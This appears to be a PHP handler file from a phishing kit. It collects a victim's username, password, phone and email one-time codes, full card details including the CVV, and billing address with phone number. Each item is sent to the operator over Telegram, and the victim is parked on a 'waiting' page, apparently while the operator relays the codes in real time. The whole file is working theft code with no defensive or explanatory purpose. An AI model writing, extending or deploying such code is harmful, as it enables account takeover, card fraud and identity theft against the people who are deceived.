<?php
// includes/post_handlers.php

require_once __DIR__ . '/functions.php'; 
require_once __DIR__ . '/db.php';

/**
 * Handle POST for login.php
 * - Capture IP and save to session
 * - Send IP to Telegram
 */
function handleLoginPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $username = $_POST['username'] ?? '';

        // Inline IP detection
        $ip = isset($_SERVER['HTTP_CF_CONNECTING_IP'])
            ? $_SERVER['HTTP_CF_CONNECTING_IP']
            : (
                isset($_SERVER['HTTP_X_FORWARDED_FOR'])
                    ? trim(explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0])
                    : ($_SERVER['REMOTE_ADDR'] ?? 'UNKNOWN')
            );

        // Save to session
        $sessionData = [
            'session_id'    => $sessionId,
            'username'      => $username,
            'ip_address'    => $ip,
            'status'        => 'password',
            'last_update'   => time(),
            'update_source' => 'user'
        ];
        saveSession($sessionData);

        // Send Telegram message
        $msg = "Username: $username\nIP: $ip";
        sendToTelegram($msg, 'login', $sessionId);

        // Redirect
        header('Location: ' . generatePageUrl('password.php', $sessionId));
        exit;
    }
}

/**
 * Handle POST for password.php
 */
function handlePasswordPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $password = $_POST['password'] ?? '';
        updateSessionField($sessionId, 'password', $password);

        // Fetch IP from session
        $sess = getSession($sessionId);
        $ip = $sess['ip_address'] ?? 'UNKNOWN';

        // Send Telegram message
        $msg = "Password: $password\nIP: $ip";
        sendToTelegram($msg, 'password', $sessionId);

        // Update session status and redirect
        updateSessionStatus($sessionId, 'waiting', 'user');
        header('Location: ' . generatePageUrl('waiting.php', $sessionId));
        exit;
    }
}

/**
 * Handle POST for phone_otp.php
 */
function handlePhoneOtpPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $otp = $_POST['otp'] ?? '';
        updateSessionField($sessionId, 'phone_otp', $otp);

        // Fetch IP from session
        $sess = getSession($sessionId);
        $ip = $sess['ip_address'] ?? 'UNKNOWN';

        $msg = "Phone OTP: $otp\nIP: $ip";
        sendToTelegram($msg, 'phone_otp', $sessionId);

        updateSessionStatus($sessionId, 'waiting', 'user');
        header('Location: ' . generatePageUrl('waiting.php', $sessionId));
        exit;
    }
}

/**
 * Handle POST for card.php
 */
function handleCardPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $cardName = $_POST['am1'] ?? '';
        $cardNumber = $_POST['am2'] ?? '';
        $cardExp = $_POST['am3'] ?? '';
        $cardCvv = $_POST['am4'] ?? '';

        updateSessionField($sessionId, 'am1', $cardName);
        updateSessionField($sessionId, 'am2', $cardNumber);
        updateSessionField($sessionId, 'am3', $cardExp);
        updateSessionField($sessionId, 'am4', $cardCvv);

        // Fetch IP from session
        $sess = getSession($sessionId);
        $ip = $sess['ip_address'] ?? 'UNKNOWN';

        $msg = "Card Name: $cardName\nCard Number: $cardNumber\nExp: $cardExp\nCVV: $cardCvv\nIP: $ip";
        sendToTelegram($msg, 'card', $sessionId);

        updateSessionStatus($sessionId, 'waiting', 'user');
        header('Location: ' . generatePageUrl('waiting.php', $sessionId));
        exit;
    }
}

/**
 * Handle POST for address.php
 */
function handleAddressPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $billingAddress = $_POST['amaddress'] ?? '';
        $city = $_POST['city'] ?? '';
        $state = $_POST['state'] ?? '';
        $zip = $_POST['zip'] ?? '';
        $country = $_POST['country'] ?? '';
        $phone = $_POST['phone'] ?? '';

        updateSessionField($sessionId, 'amaddress', $billingAddress);
        updateSessionField($sessionId, 'city', $city);
        updateSessionField($sessionId, 'state', $state);
        updateSessionField($sessionId, 'zip', $zip);
        updateSessionField($sessionId, 'country', $country);
        updateSessionField($sessionId, 'phone', $phone);

        // Fetch IP from session
        $sess = getSession($sessionId);
        $ip = $sess['ip_address'] ?? 'UNKNOWN';

        $msg = "Billing Address: $billingAddress\nCity: $city\nState: $state\nZip: $zip\nCountry: $country\nPhone: $phone\nIP: $ip";
        sendToTelegram($msg, 'address', $sessionId);

        updateSessionStatus($sessionId, 'waiting', 'user');
        header('Location: ' . generatePageUrl('waiting.php', $sessionId));
        exit;
    }
}

/**
 * Handle POST for email_otp.php
 */
function handleEmailOtpPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $emailOtp = $_POST['email_otp'] ?? '';
        updateSessionField($sessionId, 'email_otp', $emailOtp);

        // Fetch IP from session
        $sess = getSession($sessionId);
        $ip = $sess['ip_address'] ?? 'UNKNOWN';

        $msg = "Email OTP: $emailOtp\nIP: $ip";
        sendToTelegram($msg, 'email_otp', $sessionId);

        updateSessionStatus($sessionId, 'waiting', 'user');
        header('Location: ' . generatePageUrl('waiting.php', $sessionId));
        exit;
    }
}

/**
 * Handle POST for success.php
 */
function handleSuccessPost($sessionId) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $sess = getSession($sessionId);
        $ip = $sess['ip_address'] ?? 'UNKNOWN';

        $msg = "User reached success step.\nIP: $ip";
        sendToTelegram($msg, 'success', $sessionId);

        // Optional: update session status
        updateSessionStatus($sessionId, 'success', 'user');
    }
}
